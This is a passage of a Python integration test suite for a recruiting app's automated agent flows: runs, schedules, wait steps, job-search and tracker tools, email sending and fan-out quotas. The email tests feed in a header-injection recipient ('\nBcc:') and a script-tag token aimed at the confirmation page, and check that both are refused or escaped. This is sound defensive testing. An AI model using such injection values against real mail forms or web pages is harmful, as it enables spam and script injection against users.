        client, db_session, fake_llm, ada, flow, {"n": "second"}, org
    )  # nothing queued: fails
    assert (done["status"], failed["status"]) == ("done", "failed")

    everything = (await client.get(f"{BASE}/flow-runs", headers=ada)).json()
    assert [r["id"] for r in everything] == [failed["id"], done["id"]]  # newest first
    assert {r["flow_name"] for r in everything} == {"F"} and everything[0][
        "trigger"
    ] == "manual"
    only_failed = (
        await client.get(f"{BASE}/flow-runs?status=failed", headers=ada)
    ).json()
    assert [r["id"] for r in only_failed] == [failed["id"]]
    older = (
        await client.get(
            f"{BASE}/flow-runs",
            headers=ada,
            params={"before_id": everything[0]["id"]},
        )
    ).json()
    assert [r["id"] for r in older] == [done["id"]]
    assert (
        await client.get(f"{BASE}/flow-runs?status=weird", headers=ada)
    ).status_code == 422
    assert (await client.get(f"{BASE}/flow-runs", headers=bob)).json() == []  # private
    # progress for the sidebar: counts, and the name of the step in progress
    assert (everything[1]["done_steps"], everything[1]["total_steps"]) == (3, 3)
    assert everything[1]["current_step"] is None
    await db_session.execute(
        text(
            "UPDATE flow_run_steps SET status = 'running' WHERE run_id = :r AND node_id = :n"
        ),
        {"r": UUID(failed["id"]), "n": UUID(a["id"])},
    )
    row = (await client.get(f"{BASE}/flow-runs", headers=ada)).json()[0]
    assert row["current_step"] == x["name"] and row["total_steps"] == 3

    again = await client.post(f"{BASE}/flow-runs/{done['id']}/rerun", headers=ada)
    assert again.status_code == 202 and again.json()["id"] != done["id"]
    fresh = (
        await client.get(f"{BASE}/flow-runs/{again.json()['id']}", headers=ada)
    ).json()
    assert fresh["inputs"] == {"n": "first"}  # the same inputs
    assert (
        await client.post(f"{BASE}/flow-runs/{done['id']}/rerun", headers=bob)
    ).status_code == 404


async def test_a_schedule_that_cannot_start_pauses_instead_of_retrying_forever(
    client, db_session, fake_llm: FakeLLMGateway, task_app, ada
):
    from datetime import UTC, datetime, timedelta

    from sqlalchemy import text

    from recruitai.modules.agents.flows import repository as repo
    from recruitai.modules.agents.flows import schedules

    org = await org_of(client, ada)
    uid = (await client.get(f"{BASE}/me", headers=ada)).json()["user"]["id"]
    await db_session.execute(
        text("UPDATE users SET last_active_at = now() WHERE id = :u"), {"u": uid}
    )
    x = await agent(client, ada)
    i, a, o = input_node("n"), agent_node(x), output_node("r")
    flow = await make_flow(
        client,
        ada,
        [i, a, o],
        [edge(i, a, {"notes": "{{n}}"}), edge(a, o, {"r": "{{text}}"})],
    )
    body = {"cadence": "hourly", "timezone": "UTC", "inputs": {"n": "hi"}}
    sid = UUID(
        (
            await client.post(
                f"{BASE}/flows/{flow['id']}/schedules", headers=ada, json=body
            )
        ).json()["id"]
    )
    await client.delete(
        f"{BASE}/flows/{flow['id']}", headers=ada
    )  # the flow is archived: every start is refused

    for _ in range(3):
        await repo.update_schedule(
            db_session,
            org_id=org,
            schedule_id=sid,
            values={"next_run_at": datetime.now(UTC) - timedelta(minutes=1)},
        )
        await db_session.commit()
        await schedules.run_due(db_session, now=datetime.now(UTC))
    s = await repo.get_schedule(db_session, org_id=org, schedule_id=sid)
    assert (
        s.paused_reason == "failures" and s.consecutive_failures == 3
    )  # not reset by the refusals
    # it cannot be switched back on while the flow cannot run
    assert (
        await client.patch(
            f"{BASE}/schedules/{sid}", headers=ada, json={"enabled": True}
        )
    ).status_code == 409


def tool_node(kind: str) -> dict:
    return {"type": "tool", "id": str(uuid4()), "tool": kind}


async def test_action_blocks_search_read_look_up_a_job_and_fill_the_tracker_once(
    client, db_session, fake_llm: FakeLLMGateway, task_app, ada, monkeypatch
):
    from recruitai.ai.gateway import BackendCapabilities, GroundedAnswer, Source
    from recruitai.core.email import FakeEmailSender
    from recruitai.modules.agents.blocks import tools
    from recruitai.modules.agents.flows import repository as repo
    from recruitai.modules.jobs.providers import factory
    from tests.e2e_radar_fakes import Provider
    from tests.integration.test_matching_router import _add_job

    org = await org_of(client, ada)
    pages: list[str] = []

    async def fetch(url: str) -> str:
        pages.append(url)
        return "A page about Acme."

    kit = tools.ToolKit(fetch=fetch, mail=FakeEmailSender())
    monkeypatch.setattr(factory, "france_travail_provider", lambda: Provider())
    fake_llm.caps = BackendCapabilities(web_grounding=True)
    fake_llm._grounded.append(
        GroundedAnswer(
            text="Acme hires.",
            sources=[Source("Acme", "https://acme.test")],
            queries=[],
            suggestions_html="<u>G</u>",
        )
    )
    i, web, jobs_, page, look, track, o = (
        input_node("q"),
        tool_node("web_search"),
        tool_node("job_search"),
        tool_node("read_page"),
        tool_node("job_lookup"),
        tool_node("add_to_tracker"),
        output_node("answer", "offers", "page", "title", "card"),
    )
    flow = await make_flow(
        client, ada, [i, web, jobs_, page, look, track, o],
        [
            edge(i, web, {"query": "{{q}}"}), edge(i, jobs_, {"query": "{{q}}"}),
            edge(i, page, {"url": "https://acme.test/jobs"}), edge(i, look, {"start": "{{q}}"}),
            edge(web, o, {"answer": "{{text}}"}), edge(jobs_, o, {"offers": "{{text}}"}),
            edge(page, o, {"page": "{{text}}"}), edge(look, o, {"title": "{{title}}"}),
            edge(look, track, {"company": "{{company}}", "title": "{{title}}"}),
            edge(track, o, {"card": "{{status}}"}),
        ],
    )  # fmt: skip

    needs_job = await client.post(
        f"{BASE}/flows/{flow['id']}/runs", headers=ada, json={"inputs": {"q": "dev"}}
    )
    assert (
        needs_job.status_code == 422
    )  # a job lookup asks for a job before anything runs

    job_id = await _add_job(client, fake_llm, ada)
    r = await client.post(
        f"{BASE}/flows/{flow['id']}/runs",
        headers=ada,
        json={"inputs": {"q": "dev"}, "job_id": job_id},
    )
    run_id = UUID(r.json()["id"])
    await engine.execute(db_session, fake_llm, org_id=org, run_id=run_id, kit=kit)
    run = (await client.get(f"{BASE}/flow-runs/{run_id}", headers=ada)).json()
    assert run["status"] == "done", run
    out = run["result"]
    assert out["answer"] == "Acme hires." and "Développeur Python" in out["offers"]
    assert out["page"] == "A page about Acme." and pages == ["https://acme.test/jobs"]
    assert out["card"].startswith("added:")
    web_step = next(s for s in run["steps"] if s["node_id"] == web["id"])
    assert web_step["output"]["search_suggestions_html"] == "<u>G</u>"  # shown with it
    cards = (await client.get("/api/v1/applications", headers=ada)).json()
    assert len(cards) == 1  # one tracker card

    # a step that already did its effect never does it twice; a user stops at the daily cap
    step_node = UUID(track["id"])
    me = (await client.get(f"{BASE}/me", headers=ada)).json()["user"]["id"]
    who = {"org_id": org, "user_id": UUID(me), "run_id": run_id, "node_id": step_node}
    assert (
        await repo.claim_effect(db_session, kind="add_to_tracker", daily_cap=50, **who)
        == "done"
    )
    # a repeatable action (reading a page) is only counted: a resumed step just runs again
    assert (
        await repo.claim_effect(
            db_session, kind="add_to_tracker", daily_cap=50, once=False, **who
        )
        == "new"
    )
    other = {**who, "node_id": uuid4()}
    assert (
        await repo.claim_effect(db_session, kind="add_to_tracker", daily_cap=1, **other)
        == "capped"
    )


async def test_a_wait_step_parks_the_run_without_a_worker_and_wakes_it_later(
    client, db_session, fake_llm: FakeLLMGateway, task_app, ada
):
    from datetime import UTC, datetime, timedelta

    from sqlalchemy import select

    from recruitai.modules.agents.flows import repository as repo
    from recruitai.modules.agents.flows.models import FlowRun

    org = await org_of(client, ada)
    i, w, o = input_node("v"), tool_node("wait"), output_node("r")
    w["minutes"] = 1
    flow = await make_flow(
        client, ada, [i, w, o], [edge(i, w, {"value": "{{v}}"}), edge(w, o, {"r": "{{value}}"})]
    )  # fmt: skip

    async def start() -> UUID:
        r = await client.post(
            f"{BASE}/flows/{flow['id']}/runs", headers=ada, json={"inputs": {"v": "hi"}}
        )
        assert r.status_code == 202, r.text
        return UUID(r.json()["id"])

    async def view(run_id: UUID) -> dict:
        return (await client.get(f"{BASE}/flow-runs/{run_id}", headers=ada)).json()

    async def jobs_at() -> list:
        rows = await db_session.execute(
            text(
                "SELECT scheduled_at FROM procrastinate_jobs WHERE task_name = :t AND scheduled_at IS NOT NULL"
            ),
            {"t": engine.RUN_TASK},
        )
        return [r[0] for r in rows]

    run_id = await start()
    await engine.execute(db_session, fake_llm, org_id=org, run_id=run_id)
    parked = await view(run_id)
    assert parked["status"] == "waiting" and parked["wake_at"]
    assert [s["status"] for s in parked["steps"]].count("waiting") == 1
    assert max(await jobs_at()) > datetime.now(UTC)  # a timer, not a held worker

    await engine.execute(db_session, fake_llm, org_id=org, run_id=run_id)  # too early
    assert (await view(run_id))["status"] == "waiting"
    assert not await repo.fail_lost_waiting(  # not lost yet either
        db_session,
        org_id=org,
        run_id=run_id,
        cutoff=datetime.now(UTC) - flow_runs.WAKE_GRACE,
    )
    assert (
        await flow_runs.fail_stale_runs(
            db_session, now=datetime.now(UTC), abandoned_after=timedelta(0)
        )
        == 0
    )
    assert (await view(run_id))["status"] == "waiting"

    async def wake_in_past(minutes: int) -> None:
        await db_session.execute(
            text("UPDATE flow_runs SET wake_at = now() - make_interval(mins => :m)"),
            {"m": minutes},
        )
        await db_session.commit()

    await wake_in_past(1)
    await engine.execute(db_session, fake_llm, org_id=org, run_id=run_id)
    done = await view(run_id)
    assert done["status"] == "done" and done["result"] == {"r": "hi"}
    assert next(s for s in done["steps"] if s["node_id"] == w["id"])["output"] == {
        "value": "hi"
    }

    # cancel works on a waiting run; a wake-up that fires afterwards does nothing
    cancelled = await start()
    await engine.execute(db_session, fake_llm, org_id=org, run_id=cancelled)
    assert (
        await client.post(f"{BASE}/flow-runs/{cancelled}/cancel", headers=ada)
    ).json()["status"] == "cancelled"
    await wake_in_past(1)
    await engine.execute(db_session, fake_llm, org_id=org, run_id=cancelled)
    assert (await view(cancelled))["status"] == "cancelled"

    # a wake-up job that never came: the sweep fails the run (resumable), not before the grace
    lost = await start()
    await engine.execute(db_session, fake_llm, org_id=org, run_id=lost)
    await wake_in_past(20)
    assert (
        await flow_runs.fail_stale_runs(
            db_session, now=datetime.now(UTC), abandoned_after=timedelta(minutes=10)
        )
        >= 1
    )
    assert (await view(lost))["error_code"] == "wake_lost"
    assert await end_event(db_session, org, lost) == ("error", "wake_lost")

    # waiting runs are capped per org and do not use the live-run slots
    version_id = (await view(run_id))["flow_version_id"]
    for _ in range(repo.MAX_WAITING_RUNS_PER_ORG):
        db_session.add(
            FlowRun(org_id=org, flow_id=UUID(flow["id"]), flow_version_id=UUID(version_id),
                    status="waiting", wake_at=datetime.now(UTC) + timedelta(hours=1), inputs={})
        )  # fmt: skip
    await db_session.commit()
    assert await repo.count_active_runs(db_session, org_id=org) == 0
    over = await start()
    await engine.execute(db_session, fake_llm, org_id=org, run_id=over)
    assert (await view(over))["error_code"] == "too_many_waiting"
    assert (
        await db_session.execute(select(FlowRun.id).where(FlowRun.id == over))
    ).first()


async def test_email_goes_only_to_confirmed_addresses_and_stops_when_asked(
    client, app, db_session, fake_llm: FakeLLMGateway, task_app, ada, monkeypatch
):
    from recruitai.core.email import FakeEmailSender
    from recruitai.modules.agents.blocks import tools
    from recruitai.modules.agents.contacts.router import get_sender

    org = await org_of(client, ada)
    mail = FakeEmailSender()
    app.dependency_overrides[get_sender] = lambda: mail

    async def no_fetch(url: str) -> str:
        raise AssertionError("an email flow reads no page")

    kit = tools.ToolKit(fetch=no_fetch, mail=mail)
    from recruitai.modules.agents.flows import repository as repo

    me = (await client.get(f"{BASE}/me", headers=ada)).json()["user"]
    i, send, o = input_node("to"), tool_node("send_email"), output_node("r")
    flow = await make_flow(
        client, ada, [i, send, o],
        [
            edge(i, send, {"to": "{{to}}", "subject": "Hello {{to}}", "body": "A note."}),
            edge(send, o, {"r": "{{status}}"}),
        ],
    )  # fmt: skip

    async def run(to: str) -> dict:
        r = await client.post(
            f"{BASE}/flows/{flow['id']}/runs", headers=ada, json={"inputs": {"to": to}}
        )
        await engine.execute(
            db_session, fake_llm, org_id=org, run_id=UUID(r.json()["id"]), kit=kit
        )
        return (
            await client.get(f"{BASE}/flow-runs/{r.json()['id']}", headers=ada)
        ).json()

    # nobody is an exception, not even your own address (an account can be opened with an address
    # nobody verified): refused before anything is sent
    assert (await run(me["email"]))["error_code"] == "recipient_not_allowed"
    refused = await run("Friend@Example.com")
    assert (
        refused["status"] == "failed"
        and refused["error_code"] == "recipient_not_allowed"
    )
    for bad in ("a@b.co\nBcc: x@y.co", "two@a.co, three@b.co", "not-an-address"):
        assert (await run(bad))["error_code"] == "recipient_not_allowed"
    assert mail.sent == []
    # everyone together has a daily cap too: a flood of accounts cannot get past it
    assert (
        await repo.claim_effect(
            db_session,
            org_id=org,
            user_id=UUID(me["id"]),
            run_id=uuid4(),
            node_id=uuid4(),
            kind="send_email",
            daily_cap=20,
            global_cap=0,
        )
        == "capped"
    )

    # add it: only a confirmation link goes out, and a GET on the link changes nothing
    added = await client.post(
        f"{BASE}/email-recipients", headers=ada, json={"email": " Friend@Example.com "}
    )
    assert added.status_code == 201 and added.json()["status"] == "pending"
    confirm = mail.sent[-1]
    assert (
        confirm.template == "recipient_confirm" and confirm.to == "friend@example.com"
    )
    link = confirm.context["link"].split("/api/public", 1)[1]
    assert "button" in (await client.get("/api/public" + link)).text
    assert (await run("friend@example.com"))["error_code"] == "recipient_not_allowed"
    assert "Confirmed" in (await client.post("/api/public" + link)).text
    assert (await client.post("/api/public" + link)).text.count(
        "not valid"
    ) == 1  # single use

    # now it works, with the sender, an unsubscribe link and the one-click header target
    # a link cannot carry markup into the page
    page = await client.get(
        "/api/public/email/confirm", params={"t": "'><script>x()</script>"}
    )
    assert "<script>" not in page.text

    # a provider that refuses the mail gives the slot back, so a Resume still sends it later
    async def down(*a, **k):
        raise RuntimeError("provider down")

    with monkeypatch.context() as m:
        m.setattr(mail, "send", down)
        failed = await run("friend@example.com")
    assert failed["status"] == "failed" and failed["error_code"] == "tool_failed"
    slot = {"org_id": org, "user_id": UUID(me["id"]), "run_id": UUID(failed["id"])}
    assert (
        await repo.claim_effect(
            db_session,
            node_id=UUID(send["id"]),
            kind="send_email",
            daily_cap=20,
            **slot,
        )
        == "new"
    )
    await db_session.rollback()

    assert (await run("friend@example.com"))["status"] == "done"
    sent = mail.sent[-1]
    assert (
        sent.template == "flow_message" and sent.context["sender_email"] == me["email"]
    )
    unsub = sent.context["unsubscribe_url"].split("/api/public", 1)[1]
    assert "Stop these emails" in (await client.get("/api/public" + unsub)).text

    # a flood of wrong tokens never locks a real link out (there used to be one shared limit)
    for _ in range(130):
        flood = await client.post("/api/public/email/confirm?t=junk")
        assert "not valid" in flood.text

    # the address asks to stop: blocked for everyone, gone from the list, cannot be added again
    assert "Done" in (await client.post("/api/public" + unsub)).text
    assert (await run("friend@example.com"))["error_code"] == "recipient_not_allowed"
    listed = (await client.get(f"{BASE}/email-recipients", headers=ada)).json()
    assert listed == []
    sent_before = len(mail.sent)
    again = await client.post(
        f"{BASE}/email-recipients", headers=ada, json={"email": "friend@example.com"}
    )
    # same answer as for any address (no way to learn who opted out), but nothing is sent
    assert again.status_code == 201 and len(mail.sent) == sent_before
    token = again.json()["id"]
    assert (await run("friend@example.com"))["error_code"] == "recipient_not_allowed"
    assert token  # the row exists but can never be confirmed


async def test_an_unverified_email_sends_no_mail(client, app, db_session, fake_llm):
    """Throwaway accounts mail nobody: no invite, no flow email, and an unverified address is
    never shown to outsiders as the sender."""
    from recruitai.core.email import FakeEmailSender
    from recruitai.modules.agents.blocks import tools
    from recruitai.modules.agents.contacts import service as recipients
    from recruitai.modules.agents.contacts.router import get_sender
    from tests.fixtures.auth import mint_emulator_token

    token = mint_emulator_token("uid-unverified", "unv@example.com", verified=False)
    eve = {"Authorization": f"Bearer {token}"}
    mail = FakeEmailSender()
    app.dependency_overrides[get_sender] = lambda: mail
    refused = await client.post(
        f"{BASE}/email-recipients", headers=eve, json={"email": "friend@example.com"}
    )
    assert refused.status_code == 403 and refused.json()["code"] == "email_not_verified"

    async def no_fetch(url: str) -> str:
        raise AssertionError("an email flow reads no page")

    i, send, o = input_node("to"), tool_node("send_email"), output_node("r")
    flow = await make_flow(
        client, eve, [i, send, o],
        [
            edge(i, send, {"to": "{{to}}", "subject": "Hi", "body": "A note."}),
            edge(send, o, {"r": "{{status}}"}),
        ],
    )  # fmt: skip
    r = await client.post(
        f"{BASE}/flows/{flow['id']}/runs",
        headers=eve,
        json={"inputs": {"to": "friend@example.com"}},
    )
    await engine.execute(
        db_session,
        fake_llm,
        org_id=await org_of(client, eve),
        run_id=UUID(r.json()["id"]),
        kit=tools.ToolKit(fetch=no_fetch, mail=mail),
    )
    ran = (await client.get(f"{BASE}/flow-runs/{r.json()['id']}", headers=eve)).json()
    assert ran["status"] == "failed" and ran["error_code"] == "email_not_verified"
    assert mail.sent == []
    me = (await client.get(f"{BASE}/me", headers=eve)).json()["user"]
    label = await recipients.sender_label(db_session, UUID(me["id"]), "en")
    assert label == "a user of Assistant"


async def test_confirmation_mail_cannot_be_farmed_by_removing_and_adding_again(
    client, app, ada, bob
):
    from recruitai.core.email import FakeEmailSender
    from recruitai.modules.agents.contacts.router import get_sender

    mail = FakeEmailSender()
    app.dependency_overrides[get_sender] = lambda: mail
    for _ in range(
        3
    ):  # three mails to one address a day, however it is added and removed
        added = await client.post(
            f"{BASE}/email-recipients",
            headers=ada,
            json={"email": "victim@example.com"},
        )
        assert added.status_code == 201
        await client.delete(
            f"{BASE}/email-recipients/{added.json()['id']}", headers=ada
        )
    refused = await client.post(
        f"{BASE}/email-recipients", headers=ada, json={"email": "victim@example.com"}
    )
    assert refused.status_code == 409 and len(mail.sent) == 3
    # ...also from another account
    other = await client.post(
        f"{BASE}/email-recipients", headers=bob, json={"email": "victim@example.com"}
    )
    assert other.status_code == 409
    assert "block_url" in mail.sent[0].context  # the victim can block it for good


async def test_find_offers_saves_new_offers_once_and_a_yes_exit_gates_what_follows(
    client, db_session, fake_llm: FakeLLMGateway, task_app, ada, monkeypatch
):
    from recruitai.core.email import FakeEmailSender
    from recruitai.modules.agents.blocks import tools
    from recruitai.modules.jobs.providers import factory
    from tests.e2e_radar_fakes import Provider

    org = await org_of(client, ada)

    async def no_fetch(url: str) -> str:
        raise AssertionError("no page is read")

    kit = tools.ToolKit(fetch=no_fetch, mail=FakeEmailSender())
    monkeypatch.setattr(factory, "france_travail_provider", lambda: Provider())
    i, find, cond, track, o = (
        input_node("q"),
        tool_node("find_offers"),
        {"type": "condition", "id": str(uuid4()), "op": "gt", "value": "0"},
        tool_node("add_to_tracker"),
        output_node("count", "left", "card"),
    )
    flow = await make_flow(
        client, ada, [i, find, cond, track, o],
        [
            edge(i, find, {"query": "{{q}}"}),
            edge(find, cond, {"value": "{{count}}"}),
            edge(cond, track, {}, "true"),  # a gate: no data, only "run me if yes"
            edge(i, track, {"company": "{{q}}"}),
            edge(find, o, {"count": "{{count}}", "left": "{{remaining}}"}),
            edge(track, o, {"card": "{{status}}"}),
        ],
    )  # fmt: skip

    async def go() -> dict:
        r = await client.post(
            f"{BASE}/flows/{flow['id']}/runs",
            headers=ada,
            json={"inputs": {"q": "dev"}},
        )
        run_id = UUID(r.json()["id"])
        await engine.execute(db_session, fake_llm, org_id=org, run_id=run_id, kit=kit)
        return (await client.get(f"{BASE}/flow-runs/{run_id}", headers=ada)).json()

    first, second = await go(), await go()
    assert first["status"] == second["status"] == "done"
    assert first["result"]["count"] == "3" and second["result"]["count"] == "0"
    saved = (await client.get("/api/v1/jobs", headers=ada)).json()
    assert len(saved) == 3  # the full offers are now the account's Jobs: the "old data"
    assert len((await client.get("/api/v1/applications", headers=ada)).json()) == 1
    last = {s["node_id"]: s["status"] for s in second["steps"]}
    assert last[track["id"]] == "skipped"  # nothing new: gated off


async def test_any_helper_can_receive_information_even_without_declared_inputs(
    client, db_session, fake_llm: FakeLLMGateway, task_app, ada
):
    from tests.integration.test_agents import SPEC

    org = await org_of(client, ada)
    a = await agent(client, ada, spec={**SPEC, "inputs": [], "context_sources": []})
    i, x, o = input_node("n"), agent_node(a), output_node("r")
    flow = await make_flow(
        client, ada, [i, x, o],
        [edge(i, x, {"info": "company: {{n}}"}), edge(x, o, {"r": "{{text}}"})],
    )  # fmt: skip
    fake_llm.queue(feature_of(a), TEXT(text="ok"))
    run = await run_now(client, db_session, fake_llm, ada, flow, {"n": "Acme"}, org)
    assert run["status"] == "done"
    assert '<data name="info">\ncompany: Acme\n</data>' in sent_text(fake_llm.calls[0])


async def test_for_each_starts_one_run_per_new_offer_two_at_a_time_and_within_the_quota(
    client, db_session, fake_llm: FakeLLMGateway, task_app, ada, monkeypatch
):
    import pytest
    from sqlalchemy import select

    from recruitai.core.email import FakeEmailSender
    from recruitai.modules.agents.blocks import tools
    from recruitai.modules.agents.flows import runs as flow_runs
    from recruitai.modules.agents.flows.models import FlowRun
    from recruitai.modules.jobs.providers import factory
    from tests.e2e_radar_fakes import Provider

    org = await org_of(client, ada)
    kit = tools.ToolKit(
        fetch=lambda url: None,
        mail=FakeEmailSender(),  # type: ignore[arg-type]
    )
    monkeypatch.setattr(factory, "france_travail_provider", lambda: Provider())

    # the per-offer flow: its Start step receives the offer's fields, the run gets its job
    ci, co = input_node("title", "url"), output_node("seen")
    child = await make_flow(
        client, ada, [ci, co], [edge(ci, co, {"seen": "{{title}} @ {{url}}"})]
    )
    i, find, each, o = (
        input_node("q"),
        tool_node("find_offers"),
        {**tool_node("for_each"), "flow_id": child["id"]},
        output_node("started"),
    )
    hunter = await make_flow(
        client, ada, [i, find, each, o],
        [
            edge(i, find, {"query": "{{q}}"}), edge(find, each, {"items": "{{items}}"}),
            edge(each, o, {"started": "{{started}}"}),
        ],
    )  # fmt: skip

    async def go(flow: dict) -> dict:
        r = await client.post(
            f"{BASE}/flows/{flow['id']}/runs",
            headers=ada,
            json={"inputs": {"q": "dev"}},
        )
        await engine.execute(
            db_session, fake_llm, org_id=org, run_id=UUID(r.json()["id"]), kit=kit
        )
        return (
            await client.get(f"{BASE}/flow-runs/{r.json()['id']}", headers=ada)
        ).json()

    first = await go(hunter)
    assert first["status"] == "done" and first["result"]["started"] == "3", first
    kids = (
        (
            await db_session.execute(
                select(FlowRun).where(FlowRun.parent_run_id.is_not(None))
            )
        )
        .scalars()
        .all()
    )
    assert len(kids) == 3 and {k.trigger for k in kids} == {"flow"}
    assert all(
        k.job_id is not None for k in kids
    )  # each started run works on its own offer
    assert all(k.inputs["url"].startswith("https://x.test/") for k in kids)
    for k in kids:  # a started run is an ordinary run
        await engine.execute(db_session, fake_llm, org_id=org, run_id=k.id, kit=kit)
    done = [
        (await client.get(f"{BASE}/flow-runs/{k.id}", headers=ada)).json() for k in kids
    ]
    assert {d["status"] for d in done} == {"done"} and all(
        d["parent_run_id"] for d in done
    )

    # a resumed for_each starts nothing twice: the same items give the same runs
    parent = (
        await db_session.execute(select(FlowRun).where(FlowRun.id == UUID(first["id"])))
    ).scalar_one()
    items = [{**k.inputs, "job_id": str(k.job_id)} for k in kids]
    again = await flow_runs.fan_out(
        db_session,
        parent=parent,
        flow_id=UUID(child["id"]),
        items=items,
        daily_quota=50,
    )
    assert {r.id for r in again} == {k.id for k in kids}

    # the quota: a target with one model call and room for one run starts one, then says so;
    # after the quota is back, a Resume starts only the missing ones
    x = await agent(client, ada)
    ai, ax, ao = input_node("title", "url"), agent_node(x), output_node("r")
    costly = await make_flow(
        client, ada, [ai, ax, ao],
        [edge(ai, ax, {"notes": "{{title}}"}), edge(ax, ao, {"r": "{{text}}"})],
    )  # fmt: skip
    fresh = [{"title": f"t{n}", "url": f"https://x.test/{n}"} for n in range(3)]
    with pytest.raises(DailyLimit):
        await flow_runs.fan_out(
            db_session,
            parent=parent,
            flow_id=UUID(costly["id"]),
            items=fresh,
            daily_quota=1,
        )
    started = (
        (
            await db_session.execute(
                select(FlowRun).where(FlowRun.flow_id == UUID(costly["id"]))
            )
        )
        .scalars()
        .all()
    )
    assert len(started) == 1
    rest = await flow_runs.fan_out(
        db_session,
        parent=parent,
        flow_id=UUID(costly["id"]),
        items=fresh,
        daily_quota=50,
    )
    assert len(rest) == 3 and started[0].id in {r.id for r in rest}

    # one level only: a flow that fans out cannot be the target
    bad = await client.post(
        f"{BASE}/flows/{child['id']}/versions",
        headers=ada,
        json={
            "based_on": 1,
            "graph": {
                "nodes": [ci, {**tool_node("for_each"), "flow_id": hunter["id"]}, co],
                "edges": [],
            },
        },
    )
    assert bad.status_code == 201  # saving with problems is allowed...
    detail = (await client.get(f"{BASE}/flows/{hunter['id']}", headers=ada)).json()
    assert "target_nested" in {
        x["code"] for x in detail["issues"]
    }  # ...but it cannot run
    refused = await client.post(
        f"{BASE}/flows/{hunter['id']}/runs", headers=ada, json={"inputs": {"q": "dev"}}
    )
    assert refused.status_code == 422


async def test_fit_check_runs_the_apps_fit_analysis_once_and_a_low_score_skips_the_rest(
    client, db_session, fake_llm: FakeLLMGateway, task_app, ada
):
    from recruitai.ai.prompts import fit
    from recruitai.modules.matching.schemas import FitCheck
    from tests.integration.test_matching_router import _add_job, _add_profile
    from tests.unit.test_schemas import VALID

    org = await org_of(client, ada)
    await _add_profile(client, fake_llm, ada)
    job_id = await _add_job(client, fake_llm, ada)
    low = FitCheck.model_validate({**VALID, "fit_score": 40})

    x = await agent(client, ada)
    i, fitn, cond, nxt, o = (
        input_node("n"),
        tool_node("fit_check"),
        {"type": "condition", "id": str(uuid4()), "op": "gt", "value": "60"},
        agent_node(x),
        output_node("score", "verdict", "after"),
    )
    flow = await make_flow(
        client, ada, [i, fitn, cond, nxt, o],
        [
            edge(i, fitn, {"employer": "startup"}),
            edge(fitn, cond, {"value": "{{score}}"}),
            edge(cond, nxt, {"notes": "{{value}}"}, "true"),
            edge(fitn, o, {"score": "{{score}}", "verdict": "{{verdict}}"}),
            edge(nxt, o, {"after": "{{text}}"}),
        ],
    )  # fmt: skip

    no_job = await client.post(
        f"{BASE}/flows/{flow['id']}/runs", headers=ada, json={"inputs": {"n": "x"}}
    )
    assert no_job.status_code == 422  # a fit check asks for a job before anything runs

    fake_llm.queue(fit.PROMPT_VERSION, low)
    before = len(fake_llm.calls)
    run = await run_now(
        client, db_session, fake_llm, ada, flow, {"n": "x"}, org, job_id
    )
    assert run["status"] == "done" and run["result"]["score"] == "40"
    assert (
        run["result"]["verdict"] and run["result"]["after"] == ""
    )  # below 60: skipped
    assert (
        len(fake_llm.calls) == before + 1
    )  # one model call, none for the skipped helper

    again = await run_now(
        client, db_session, fake_llm, ada, flow, {"n": "x"}, org, job_id
    )
    assert (
        again["result"]["score"] == "40" and len(fake_llm.calls) == before + 1
    )  # reused


async def test_find_offers_keeps_going_when_one_offer_cannot_be_fetched(
    client, db_session, fake_llm: FakeLLMGateway, task_app, ada, monkeypatch
):
    from recruitai.core.email import FakeEmailSender
    from recruitai.modules.agents.blocks import tools
    from recruitai.modules.jobs.providers import factory
    from tests.e2e_radar_fakes import OFFERS, Provider

    bad = list(OFFERS)[1]

    class Flaky(Provider):
        async def detail(self, job_id: str):  # type: ignore[no-untyped-def]
            if job_id == bad:
                raise RuntimeError("provider down for this offer")
            return await super().detail(job_id)

    org = await org_of(client, ada)

    async def no_fetch(url: str) -> str:
        raise AssertionError("no page is read")

    kit = tools.ToolKit(fetch=no_fetch, mail=FakeEmailSender())
    monkeypatch.setattr(factory, "france_travail_provider", lambda: Flaky())
    i, find, o = input_node("q"), tool_node("find_offers"), output_node("count", "left")
    flow = await make_flow(
        client, ada, [i, find, o],
        [edge(i, find, {"query": "{{q}}"}), edge(find, o, {"count": "{{count}}", "left": "{{remaining}}"})],
    )  # fmt: skip
    r = await client.post(
        f"{BASE}/flows/{flow['id']}/runs", headers=ada, json={"inputs": {"q": "dev"}}
    )
    await engine.execute(
        db_session, fake_llm, org_id=org, run_id=UUID(r.json()["id"]), kit=kit
    )
    run = (await client.get(f"{BASE}/flow-runs/{r.json()['id']}", headers=ada)).json()
    assert run["status"] == "done" and run["result"]["count"] == "2", (
        run
    )  # the others still saved
    assert len((await client.get("/api/v1/jobs", headers=ada)).json()) == 2
    assert run["result"]["left"] == "1"  # the one that failed comes back next time


async def test_find_offers_reads_a_typed_sentence_like_the_jobs_page_and_falls_back_to_the_text(
    client, db_session, fake_llm: FakeLLMGateway, task_app, ada, monkeypatch
):
    from recruitai.ai.prompts import jobs as job_prompts
    from recruitai.core.email import FakeEmailSender
    from recruitai.modules.agents.blocks import tools
    from recruitai.modules.jobs.providers import factory
    from recruitai.modules.jobs.schemas import ParsedQuery
    from tests.e2e_radar_fakes import Provider

    seen: list[dict] = []

    class Spy(Provider):
        async def search(self, **kw):  # type: ignore[no-untyped-def]
            seen.append(kw)
            return await super().search(**kw)

    org = await org_of(client, ada)

    async def no_fetch(url: str) -> str:
        raise AssertionError("no page is read")

    kit = tools.ToolKit(fetch=no_fetch, mail=FakeEmailSender())
    monkeypatch.setattr(factory, "france_travail_provider", lambda: Spy())
    i, find, o = input_node("q"), tool_node("find_offers"), output_node("count")
    flow = await make_flow(
        client, ada, [i, find, o],
        [edge(i, find, {"query": "{{q}}"}), edge(find, o, {"count": "{{count}}"})],
    )  # fmt: skip

    async def go(text: str) -> dict:
        r = await client.post(
            f"{BASE}/flows/{flow['id']}/runs", headers=ada, json={"inputs": {"q": text}}
        )
        await engine.execute(
            db_session, fake_llm, org_id=org, run_id=UUID(r.json()["id"]), kit=kit
        )
        return (
            await client.get(f"{BASE}/flow-runs/{r.json()['id']}", headers=ada)
        ).json()

    fake_llm.queue(
        job_prompts.JOB_QUERY_VERSION,
        ParsedQuery(
            keywords="AI engineer",
            places=["Paris"],
            contract_types=["CDI"],
            remote=False,
            notes=[],
        ),
    )
    assert (await go("AI engineer in Paris, CDI"))["status"] == "done"
    assert seen[-1]["query"] == "AI engineer" and seen[-1]["department"] == "75"
    assert seen[-1]["contract_type"] == "CDI"  # a sentence became real filters

    await go(
        "ingénieur IA"
    )  # nothing queued for the model: the text itself is searched
